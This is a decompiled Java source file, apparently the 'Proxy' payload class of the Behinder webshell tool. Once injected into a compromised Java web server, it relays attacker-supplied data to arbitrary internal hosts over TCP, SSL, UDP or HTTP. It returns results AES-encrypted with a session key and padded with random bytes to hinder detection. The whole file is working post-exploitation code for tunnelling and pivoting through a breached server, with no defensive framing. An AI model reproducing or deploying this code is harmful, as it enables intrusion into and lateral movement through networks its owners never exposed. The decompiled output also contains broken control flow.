/*
 * Decompiled with CFR 0.153-SNAPSHOT (d6f6758-dirty).
 */
package net.rebeyond.behinder.payload.java;

import java.io.ByteArrayOutputStream;
import java.io.DataInputStream;
import java.io.DataOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.lang.reflect.Method;
import java.net.ConnectException;
import java.net.DatagramPacket;
import java.net.DatagramSocket;
import java.net.HttpURLConnection;
import java.net.InetSocketAddress;
import java.net.SocketTimeoutException;
import java.net.URL;
import java.nio.channels.SocketChannel;
import java.util.Arrays;
import java.util.Enumeration;
import java.util.HashMap;
import java.util.Map;
import java.util.Random;
import java.util.zip.GZIPInputStream;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
import javax.net.ssl.SSLSocket;
import javax.net.ssl.SSLSocketFactory;

public class Proxy {
    public static String target;
    public static String type;
    public static String payloadBody;
    private Object Request;
    private Object Response;
    private Object Session;

    /*
     * WARNING - Removed try catching itself - possible behaviour change.
     * Loose catch block
     */
    public boolean equals(Object obj) {
        block24: {
            HashMap<String, String> result;
            block23: {
                byte[] resData;
                result = new HashMap<String, String>();
                this.fillContext(obj);
                if (type.equals("TCP")) {
                    try {
                        resData = this.doTCP();
                        result.put("msg", Proxy.base64encode(resData));
                        result.put("status", "success");
                    } catch (ConnectException e) {
                        result.put("msg", "closed");
                        result.put("status", "fail");
                    } catch (SocketTimeoutException e) {
                        result.put("msg", "timeout");
                        result.put("status", "fail");
                    }
                    break block23;
                }
                if (type.equals("SSL")) {
                    try {
                        resData = this.doSSL();
                        result.put("msg", Proxy.base64encode(resData));
                        result.put("status", "success");
                    } catch (ConnectException e) {
                        result.put("msg", "closed");
                        result.put("status", "fail");
                    } catch (SocketTimeoutException e) {
                        result.put("msg", "timeout");
                        result.put("status", "fail");
                    }
                    break block23;
                }
                if (type.equals("UDP")) {
                    try {
                        resData = this.doUDP();
                        result.put("msg", Proxy.base64encode(resData));
                        result.put("status", "success");
                    } catch (SocketTimeoutException e) {
                        result.put("msg", "closed");
                        result.put("status", "fail");
                    }
                    break block23;
                }
                if (!type.equals("HTTP")) break block23;
                HashMap<String, String> headers = (HashMap<String, String>)this.sessionGetAttribute(this.Session, target);
                if (headers == null) {
                    headers = new HashMap<String, String>();
                }
                Map<String, Object> transResultObj = this.sendPostRequestBinary(target, headers, this.base64decode(payloadBody));
                Map responseHeader = (Map)transResultObj.get("header");
                for (String headerName : responseHeader.keySet()) {
                    if (headerName == null || !headerName.equalsIgnoreCase("Set-Cookie")) continue;
                    headers.put("Cookie", (String)responseHeader.get(headerName));
                }
                if (!((String)responseHeader.get("status")).equals("200")) break block23;
                Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                Method write = so.getClass().getMethod("write", byte[].class);
                write.invoke(so, transResultObj.get("data"));
                so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
            }
            try {
                Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                Method write = so.getClass().getMethod("write", byte[].class);
                write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
            } catch (Exception so) {}
            break block24;
            catch (Exception e) {
                try {
                    e.printStackTrace();
                    result.put("msg", "exception");
                    result.put("status", "fail");
                } catch (Throwable throwable) {
                    try {
                        Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                        Method write = so.getClass().getMethod("write", byte[].class);
                        write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                        so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                        so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                    } catch (Exception exception) {
                        // empty catch block
                    }
                    throw throwable;
                }
                try {
                    Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write = so.getClass().getMethod("write", byte[].class);
                    write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                    so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                    so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                } catch (Exception exception) {}
            }
        }
        return true;
    }

    private byte[] doTCP() throws Exception {
        SocketChannel socketChannel = SocketChannel.open();
        socketChannel.connect(new InetSocketAddress(target.split(":")[0], Integer.parseInt(target.split(":")[1])));
        socketChannel.socket().setSoTimeout(6000);
        byte[] payload = this.base64decode(payloadBody);
        socketChannel.socket().getOutputStream().write(payload);
        socketChannel.socket().getOutputStream().flush();
        byte[] buf = new byte[10240];
        int length = socketChannel.socket().getInputStream().read(buf);
        if (length < 0) {
            throw new SocketTimeoutException("timeout");
        }
        return Arrays.copyOfRange(buf, 0, length);
    }

    private byte[] doSSL() {
        String host = target.split(":")[0];
        int port = Integer.parseInt(target.split(":")[1]);
        try {
            SSLSocketFactory factory2 = (SSLSocketFactory)SSLSocketFactory.getDefault();
            SSLSocket socket = (SSLSocket)factory2.createSocket(host, port);
            socket.startHandshake();
            DataOutputStream out = new DataOutputStream(socket.getOutputStream());
            out.write(this.base64decode(payloadBody));
            out.flush();
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            byte[] buff = new byte[1024];
            DataInputStream in = new DataInputStream(socket.getInputStream());
            int length = in.read(buff);
            while (length > 0) {
                bos.write(buff, 0, length);
                length = in.read(buff);
            }
            out.close();
            in.close();
            bos.close();
            socket.close();
            return bos.toByteArray();
        } catch (Exception e) {
            e.printStackTrace();
            return null;
        }
    }

    private byte[] doUDP() throws Exception {
        byte[] payload = this.base64decode(payloadBody);
        DatagramSocket udpSocket = new DatagramSocket();
        udpSocket.setSoTimeout(6000);
        DatagramPacket sendPacket = new DatagramPacket(payload, payload.length, new InetSocketAddress(target.split(":")[0], Integer.parseInt(target.split(":")[1])));
        udpSocket.send(sendPacket);
        byte[] buf = new byte[1024];
        DatagramPacket receivePacket = new DatagramPacket(buf, buf.length);
        udpSocket.receive(receivePacket);
        int length = receivePacket.getLength();
        if (length < 0) {
            throw new Exception("error");
        }
        return Arrays.copyOfRange(buf, 0, length);
    }

    private byte[] readLine(InputStream in) throws IOException {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        int c = -1;
        while ((c = in.read()) != -1 && c != 10 && c != 13) {
            bos.write(c);
        }
        return bos.toByteArray();
    }

    private void setHeader(String key, String value) {
        try {
            this.Response.getClass().getMethod("setHeader", String.class, String.class).invoke(this.Response, key, value);
        } catch (Exception exception) {
            // empty catch block
        }
    }

    private Map<String, Object> sendPostRequestBinary(String urlPath, Map<String, String> header, byte[] data) throws Exception {
        HashMap<String, Object> result = new HashMap<String, Object>();
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        URL url = new URL(urlPath);
        HttpURLConnection conn = (HttpURLConnection)url.openConnection();
        conn.setConnectTimeout(15000);
        conn.setUseCaches(false);
        conn.setRequestMethod("POST");
        if (header != null) {
            Object[] keys2 = header.keySet().toArray();
            Arrays.sort(keys2);
            for (Object key : keys2) {
                conn.setRequestProperty(key.toString(), header.get(key));
            }
        }
        conn.setDoOutput(true);
        conn.setDoInput(true);
        conn.setUseCaches(false);
        OutputStream outwritestream = conn.getOutputStream();
        outwritestream.write(data);
        outwritestream.flush();
        outwritestream.close();
        if (conn.getResponseCode() == 200) {
            byte[] buffer;
            DataInputStream din;
            String encoding = conn.getContentEncoding();
            if (encoding != null) {
                if (encoding != null && encoding.equals("gzip")) {
                    GZIPInputStream gZIPInputStream = null;
                    gZIPInputStream = new GZIPInputStream(conn.getInputStream());
                    DataInputStream din2 = new DataInputStream(gZIPInputStream);
                    byte[] buffer2 = new byte[1024];
                    int length = 0;
                    while ((length = din2.read(buffer2)) != -1) {
                        bos.write(buffer2, 0, length);
                    }
                } else {
                    din = new DataInputStream(conn.getInputStream());
                    buffer = new byte[1024];
                    int length = 0;
                    while ((length = din.read(buffer)) != -1) {
                        bos.write(buffer, 0, length);
                    }
                }
            } else {
                din = new DataInputStream(conn.getInputStream());
                buffer = new byte[1024];
                int length = 0;
                while ((length = din.read(buffer)) != -1) {
                    bos.write(buffer, 0, length);
                }
            }
        } else {
            DataInputStream din = new DataInputStream(conn.getErrorStream());
            byte[] buffer = new byte[1024];
            int length = 0;
            while ((length = din.read(buffer)) != -1) {
                bos.write(buffer, 0, length);
            }
            throw new Exception(new String(bos.toByteArray(), "GBK"));
        }
        byte[] resData = bos.toByteArray();
        result.put("data", resData);
        HashMap<String, String> responseHeader = new HashMap<String, String>();
        for (String key : conn.getHeaderFields().keySet()) {
            responseHeader.put(key, conn.getHeaderField(key));
        }
        responseHeader.put("status", conn.getResponseCode() + "");
        result.put("header", responseHeader);
        return result;
    }

    private byte[] Encrypt(byte[] bs) throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        byte[] raw = key.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, "AES");
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(bs);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        bos.write(encrypted);
        bos.write(this.getMagic());
        return bos.toByteArray();
    }

    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map objMap = (Map)obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    private byte[] base64decode(String text) throws Exception {
        String version2 = System.getProperty("java.version");
        byte[] result = null;
        try {
            if (version2.compareTo("1.9") >= 0) {
                this.getClass();
                Class<?> Base642 = Class.forName("java.util.Base64");
                Object Decoder2 = Base642.getMethod("getDecoder", null).invoke(Base642, null);
                result = (byte[])Decoder2.getClass().getMethod("decode", String.class).invoke(Decoder2, text);
            } else {
                this.getClass();
                Class<?> Base643 = Class.forName("sun.misc.BASE64Decoder");
                Object Decoder3 = Base643.newInstance();
                result = (byte[])Decoder3.getClass().getMethod("decodeBuffer", String.class).invoke(Decoder3, text);
            }
        } catch (Exception exception) {
            // empty catch block
        }
        return result;
    }

    private Object sessionGetAttribute(Object session, String key) {
        Object result = null;
        try {
            result = session.getClass().getMethod("getAttribute", String.class).invoke(session, key);
        } catch (Exception e) {
            e.printStackTrace();
        }
        return result;
    }

    private void sessionSetAttribute(Object session, String key, Object value) {
        try {
            session.getClass().getMethod("setAttribute", String.class, Object.class).invoke(session, key, value);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private Enumeration<String> getHeaderNames(Object request) {
        Enumeration result = null;
        try {
            result = (Enumeration)request.getClass().getMethod("getHeaderNames", new Class[0]).invoke(request, new Object[0]);
        } catch (Exception exception) {
            // empty catch block
        }
        return result;
    }

    private String getHeader(Object request, String headerName) {
        String result = null;
        try {
            result = request.getClass().getMethod("getHeader", String.class).invoke(request, headerName).toString();
        } catch (Exception exception) {
            // empty catch block
        }
        return result;
    }

    private static String base64encode(byte[] content) throws Exception {
        String result = "";
        String version2 = System.getProperty("java.version");
        if (version2.compareTo("1.9") >= 0) {
            Class<?> Base642 = Class.forName("java.util.Base64");
            Object Encoder2 = Base642.getMethod("getEncoder", null).invoke(Base642, null);
            result = (String)Encoder2.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder2, new Object[]{content});
        } else {
            Class<?> Base643 = Class.forName("sun.misc.BASE64Encoder");
            Object Encoder3 = Base643.newInstance();
            result = (String)Encoder3.getClass().getMethod("encode", byte[].class).invoke(Encoder3, new Object[]{content});
            result = result.replace("\n", "").replace("\r", "");
        }
        return result;
    }

    private String buildJson(Map<String, String> entity, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        String version2 = System.getProperty("java.version");
        sb.append("{");
        for (String key : entity.keySet()) {
            sb.append("\"" + key + "\":\"");
            String value = entity.get(key).toString();
            if (encode) {
                Object Encoder2;
                Class<?> Base642;
                if (version2.compareTo("1.9") >= 0) {
                    this.getClass();
                    Base642 = Class.forName("java.util.Base64");
                    Encoder2 = Base642.getMethod("getEncoder", null).invoke(Base642, null);
                    value = (String)Encoder2.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder2, new Object[]{value.getBytes("UTF-8")});
                } else {
                    this.getClass();
                    Base642 = Class.forName("sun.misc.BASE64Encoder");
                    Encoder2 = Base642.newInstance();
                    value = (String)Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, new Object[]{value.getBytes("UTF-8")});
                    value = value.replace("\n", "").replace("\r", "");
                }
            }
            sb.append(value);
            sb.append("\",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("}");
        return sb.toString();
    }

    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; ++i) {
            buf[i] = (byte)random.nextInt(256);
        }
        return buf;
    }
}

